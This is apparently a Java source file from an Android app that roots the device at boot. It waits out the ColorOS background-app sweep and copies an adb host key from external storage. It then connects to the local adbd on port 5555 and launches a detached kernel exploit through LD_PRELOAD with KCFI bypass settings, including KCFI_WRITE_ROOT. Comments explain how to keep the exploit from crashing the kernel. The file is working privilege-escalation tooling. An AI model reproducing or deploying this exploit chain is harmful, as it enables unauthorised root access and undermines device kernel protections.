package dev.ghostroot.boot;

import android.content.Context;
import android.content.SharedPreferences;
import android.util.Log;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.FileReader;

final class GhostBoot {
    static volatile boolean started = false;
    static Context ctx;

    static String bootId() {
        try {
            BufferedReader r = new BufferedReader(new FileReader("/proc/sys/kernel/random/boot_id"));
            String s = r.readLine();
            r.close();
            return s;
        } catch (Throwable t) {
            return null;
        }
    }

    static void start(Context c, String filesDir) {
        ctx = c;
        if (started) return;
        started = true;
        try {
            if (new File("/sbin/su").exists() || new File("/sbin/.magisk").exists()) {
                Log.i("GhostBoot", "already rooted, skip");
                return;
            }
            String bid = bootId();
            SharedPreferences sp = c.getSharedPreferences("ghost", Context.MODE_PRIVATE);
            if (bid != null && bid.equals(sp.getString("boot_id", ""))) {
                Log.i("GhostBoot", "already attempted this boot, skip");
                return;
            }
            /* ColorOS (Athena OppoClearSystemService) sweeps background apps
             * shortly after boot and kills us.  Wait for that sweep to finish
             * before touching the kernel: a killed attempt mid-punch leaves
             * state that makes the next punch unsafe. */
            long up = android.os.SystemClock.elapsedRealtime();
            Log.i("GhostBoot", "uptime_ms=" + up + " waiting if < 90000 boot=" + bid);
            while (up < 90000) {
                try { Thread.sleep(2000); } catch (InterruptedException e) { return; }
                up = android.os.SystemClock.elapsedRealtime();
                if (new File("/sbin/su").exists()) { Log.i("GhostBoot", "rooted while waiting"); return; }
            }
            File key = prepareKey(filesDir);
            if (key == null) { Log.i("GhostBoot", "no adbkey"); return; }
            Log.i("GhostBoot", "uptime reached, connecting local adbd");
            /* The exploit must run in a shell-domain process: an app process
             * carries a seccomp filter that destabilises the KCFI punch.
             * adbd listens on TCP 127.0.0.1:5555 (persist.adb.tcp.port) and
             * authenticates with the host key copied into files/. */
            /* Launch detached and let the shell exit on its own: if the adb
             * session is closed while the shell is still alive (app killed
             * by an update, etc.) adbd kills the process group and the
             * exploit dies -> its corrupted fds crash the kernel on exit.
             * Keeping the shell alive for 2 s lets setsid() complete before
             * the shell exits, so a normal exit closes the session cleanly. */
            String cmd = "cd /data/local/tmp && (" +
                    "setsid env" +
                    " LD_PRELOAD=./preload_cph1943.so" +
                    " KCFI_UNLOCK_CHAIN=early KCFI_MAX_ATTEMPTS=1" +
                    " KCFI_FOPS_RW=file KCFI_WRITE_ROOT=1 KCFI_HOLD_FOREVER=1" +
                    " KCFI_G29=1 KCFI_SID_PID=$(pidof adbd) id" +
                    " > groot.log 2>&1 </dev/null &)" +
                    "; sleep 2; echo LAUNCHED";
            AdbLocal.run(key.getAbsolutePath(), cmd);
            if (bid != null) sp.edit().putString("boot_id", bid).apply();
        } catch (Throwable t) {
            Log.e("GhostBoot", "fail", t);
        }
    }

    static File prepareKey(String filesDir) {
        File key = new File(filesDir, "adbkey");
        if (key.exists()) return key;
        try {
            File ext = new File(android.os.Environment.getExternalStorageDirectory(),
                    "Android/data/dev.ghostroot.boot/files/adbkey");
            if (!ext.exists()) return null;
            FileInputStream in = new FileInputStream(ext);
            FileOutputStream out = new FileOutputStream(key);
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) > 0) out.write(buf, 0, n);
            in.close();
            out.close();
            return key.exists() ? key : null;
        } catch (Throwable t) {
            Log.i("GhostBoot", "key copy fail " + t);
            return null;
        }
    }
}
